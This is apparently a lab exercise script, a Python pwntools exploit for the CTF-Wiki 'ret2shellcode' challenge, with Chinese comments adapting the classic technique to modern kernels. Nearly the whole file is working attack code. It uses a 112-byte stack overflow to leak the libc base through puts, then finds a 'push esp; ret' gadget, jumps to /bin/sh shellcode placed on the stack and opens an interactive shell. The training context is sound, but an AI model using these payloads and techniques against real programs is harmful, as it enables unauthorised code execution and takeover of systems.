#!/usr/bin/env python3
"""
实验 2A - ret2shellcode
题目：ret2shellcode-example（CTF-Wiki basic-rop）

课堂环境里 bss 段是 RWX，经典做法是把 shellcode 写入 buf2(0x0804a080)
并跳过去。但 Ubuntu 24.04 / Linux 7.0 上该段实际映射为 rw-p，
经典 payload 会 SIGSEGV。本脚本保留经典思路的分析，同时给出适配现代内核的做法：

1) 第一次溢出用 puts(__libc_start_main@got) 泄露 libc 基址，回到 main；
2) 第二次溢出把返回地址改成 libc 中的 `push esp; ret`，并把 shellcode
   紧贴在返回地址之后。ret 之后 esp 正好指向 shellcode，栈段在新内核上
   仍是 rwxp，因此 shellcode 可执行。

偏移：112 字节；libc 中 push esp; ret 的偏移由运行时从 libc 文件解析。
"""
from pwn import *
from common import binary, libc_i386

context.arch = "i386"
context.os = "linux"
context.log_level = "info"

BUF2 = 0x0804A080  # 课堂版经典目标（现代内核上不可执行）


def find_push_esp_ret(libc_path: str) -> int:
    """在当前 libc 的可执行段中定位 push esp; ret (54 c3)。"""
    elf = ELF(libc_path, checksec=False)
    data = open(libc_path, "rb").read()
    for seg in elf.segments:
        if not (seg.header.p_flags & 1):
            continue
        start = seg.header.p_offset
        end = start + seg.header.p_filesz
        for off in range(start, end):
            if data.startswith(b"\x54\xc3", off):
                return elf.offset_to_vaddr(off)
    raise RuntimeError("libc 中未找到 push esp; ret")


def main():
    path = binary("ret2shellcode")
    libc_path = libc_i386()
    elf = ELF(path, checksec=False)
    libc = ELF(libc_path, checksec=False)

    io = process(path)
    puts_plt = elf.plt["puts"]
    libc_start_got = elf.got["__libc_start_main"]
    start_addr = elf.symbols["_start"]

    # 阶段一：泄露 libc
    io.recvuntil(b"No system for you this time !!!")
    payload = flat([b"a" * 112, p32(puts_plt), p32(start_addr), p32(libc_start_got)])
    io.sendline(payload)
    io.recvuntil(b"bye bye ~")
    leak = io.recvline().strip().ljust(4, b"\x00")
    libc_base = u32(leak[:4]) - libc.symbols["__libc_start_main"]
    log.success("libc base = %#x", libc_base)

    # 阶段二：栈上 shellcode
    push_esp_ret = libc_base + find_push_esp_ret(libc_path)
    shellcode = asm(shellcraft.sh())
    log.success("push esp; ret = %#x", push_esp_ret)
    log.info("shellcode length = %d", len(shellcode))

    io.recvuntil(b"No system for you this time !!!")
    payload2 = flat([b"a" * 112, p32(push_esp_ret), shellcode])
    io.sendline(payload2)
    io.interactive()


if __name__ == "__main__":
    main()
